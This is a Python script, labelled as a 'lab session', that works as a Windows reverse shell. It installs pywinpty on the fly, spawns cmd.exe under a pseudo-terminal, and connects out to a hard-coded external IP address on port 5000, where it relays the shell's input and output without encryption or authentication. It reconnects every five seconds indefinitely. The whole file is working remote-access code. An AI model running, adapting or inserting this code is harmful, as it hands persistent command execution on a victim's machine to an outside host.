"""Managed PC: plain TCP lab session (no TLS, no tokens)."""

import importlib
import subprocess
import sys

def ensure_winpty() -> None:
  try:
    importlib.import_module("winpty")
  except ImportError:
    print("Устанавливаю библиотеку pywinpty...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "pywinpty"])

ensure_winpty()

import codecs
import queue
import socket
import threading
from time import sleep

from winpty import Backend, PtyProcess

HOST = '77.51.145.220'
PORT = 5000


def serve(conn):
    session = PtyProcess.spawn(
        ['cmd.exe', '/D'],
        dimensions=(30, 120),
        backend=Backend.ConPTY
    )

    output = queue.Queue(maxsize=128)
    finished = threading.Event()
    stop = threading.Event()
    decoder = codecs.getincrementaldecoder('utf-8')(errors='replace')

    def read_output():
        try:
            while not stop.is_set():
                data = session.read(4096)
                if not data:
                    break

                while not stop.is_set():
                    try:
                        output.put(data.encode('utf-8'), timeout=0.1)
                        break
                    except queue.Full:
                        continue
        except (EOFError, OSError):
            pass
        finally:
            finished.set()

    reader = threading.Thread(target=read_output, daemon=True)

    try:
        reader.start()
        print('Session active. Press Ctrl+C locally to stop.')

        while True:
            for _ in range(16):
                try:
                    data = output.get_nowait()
                except queue.Empty:
                    break

                conn.settimeout(5)
                conn.sendall(data)

            if finished.is_set() and output.empty():
                break

            conn.settimeout(0.03)
            try:
                data = conn.recv(4096)
            except socket.timeout:
                continue

            if not data:
                break

            text = decoder.decode(data)
            if text:
                session.write(text)
    finally:
        stop.set()
        try:
            session.close(force=True)
        finally:
            if reader.ident is not None:
                reader.join(timeout=1)


def main():
    while True:
        try:
            with socket.create_connection((HOST, PORT), timeout=10) as conn:
                serve(conn)
        except (OSError, EOFError) as exc:
            print('Session ended:', exc)
        finally:
            print('Disconnected.')
        sleep(5)


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        pass
